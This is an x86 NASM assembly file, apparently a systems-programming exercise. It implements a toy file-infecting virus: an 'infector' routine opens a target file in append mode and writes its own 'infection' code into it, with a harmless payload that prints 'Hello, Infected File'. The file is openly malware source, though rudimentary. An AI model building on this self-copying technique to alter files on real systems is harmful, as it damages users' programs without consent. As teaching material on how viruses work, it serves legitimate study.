section .text
global system_call
system_call:
        push    ebp
        mov     ebp, esp
        push    ebx
        mov     eax, [ebp+8]
        mov     ebx, [ebp+12]
        mov     ecx, [ebp+16]
        mov     edx, [ebp+20]
        int     0x80
        pop     ebx
        pop     ebp
        ret

global _start
extern main
_start:
        mov     ebp, esp
        lea     eax, [ebp+4]
        push    eax
        push    dword [ebp]
        call    main
        add     esp, 8
        mov     ebx, eax
        mov     eax, 1
        int     0x80

global infection
code_start:
infection:
        push    ebx
        mov     eax, 4 ;write
        mov     ebx, 1  ;stdout
        mov     ecx, msg
        mov     edx, msg_len
        int     0x80
        pop     ebx
        ret

msg     db "Hello, Infected File", 10
msg_len equ $ - msg

global infector
infector:
        push    ebp
        mov     ebp, esp
        push    ebx
        push    esi
        mov     eax, 5 ;sys_open
        mov     ebx, [ebp+8]
        mov     ecx, 0x401    ;O_APPEND+O_WRONLY
        xor     edx, edx
        int     0x80
        cmp     eax, 0 ;error check
        jl      .cleanup
        mov     esi, eax
        mov     eax, 4
        mov     ebx, esi
        mov     ecx, code_start
        mov     edx, code_end - code_start ;size of the virus (Code + String)
        int     0x80
        mov     eax, 6 ;close
        mov     ebx, esi
        int     0x80
.cleanup:
        pop     esi
        pop     ebx
        pop     ebp
        ret

code_end:

